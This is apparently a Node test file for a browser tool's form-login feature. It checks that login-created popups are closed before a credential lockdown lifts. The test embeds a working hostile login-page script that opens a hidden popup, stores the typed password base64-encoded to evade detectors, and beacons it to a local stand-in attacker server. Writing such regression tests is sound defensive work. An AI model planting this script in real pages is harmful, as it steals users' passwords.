import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { createAuthenticatedContext } from '../tools/auth/apply.js';
import { launchBrowser } from '../tools/explorers/browser.js';
import type { FormLoginAuthConfig } from '../schemas/config.schema.js';
import { LOGIN_FORM, html, startRecordingServer } from './login-origin-test-helpers.js';

/**
 * The credential lockdown is a context route that is lifted when the login finishes. A script on
 * the approved login origin can open a same-origin `about:blank` popup, copy the typed password
 * into it, and keep a timer there that beacons the password once the lockdown is gone. Every page
 * the login created must be gone before the lockdown is lifted.
 */

const CREDS = { username: 'popup@example.test', password: ['Popup', 'Lock', 'Down', '-47'].join('') };

describe('login-created pages do not outlive the credential lockdown', () => {
  it('closes a login-created popup before lifting the lockdown, so it cannot beacon the password', async () => {
    const attacker = await startRecordingServer((_req, res) => html(res, 'ok'));
    const app = await startRecordingServer((req, res) => {
      if (req.method === 'POST' && req.url === '/session') {
        res.writeHead(303, { location: '/home', 'set-cookie': 'sid=popup-test-session; Path=/; HttpOnly' });
        res.end();
        return;
      }
      if (req.url === '/home') {
        html(res, '<h1>home</h1>');
        return;
      }
      // The popup keeps a base64 copy of the password (so no URL credential detector sees it),
      // waits until the login page is gone (the lockdown is lifted right after), then navigates
      // itself to the attacker origin with the password in the URL.
      html(
        res,
        LOGIN_FORM('/session') +
          `<script>
            const w = window.open('', 'keeper');
            w.document.write('<script>setInterval(function () {' +
              ' if (window.p && (!window.opener || window.opener.closed) && !window.sent) {' +
              '   window.sent = 1;' +
              '   setTimeout(function () { location.href = ' + JSON.stringify('${attacker.url}/beacon?d=') + ' + window.p; }, 300);' +
              ' } }, 50);<' + '/script>');
            document.getElementById('password').addEventListener('input', (e) => {
              w.p = btoa(e.target.value);
            });
          </script>`
      );
    });

    const encoded = Buffer.from(CREDS.password, 'utf8').toString('base64');
    const browser = await launchBrowser();
    try {
      const auth: FormLoginAuthConfig = {
        type: 'form-login',
        loginUrl: `${app.url}/login`,
        credentials: { ...CREDS },
        selectors: { username: '#email', password: '#password', submit: 'button[type=submit]' },
        successIndicator: { urlContains: '/home' },
      };
      const ctx = await createAuthenticatedContext(browser, auth, 8_000, app.url, { allowPrivateTargets: true });
      try {
        // Give any surviving popup timer time to fire after the lockdown is lifted.
        await new Promise((r) => setTimeout(r, 2500));
        assert.equal(
          ctx.pages().length,
          0,
          'no login-created page may remain open in the returned context'
        );
      } finally {
        await ctx.close();
      }
    } finally {
      await browser.close();
      await Promise.all([app.close(), attacker.close()]);
    }

    const leaked = attacker.requests.filter(
      (r) => r.url.includes(encoded) || r.url.includes(encodeURIComponent(encoded))
    );
    assert.deepEqual(leaked, [], 'the attacker origin must never receive the password');
  });
});
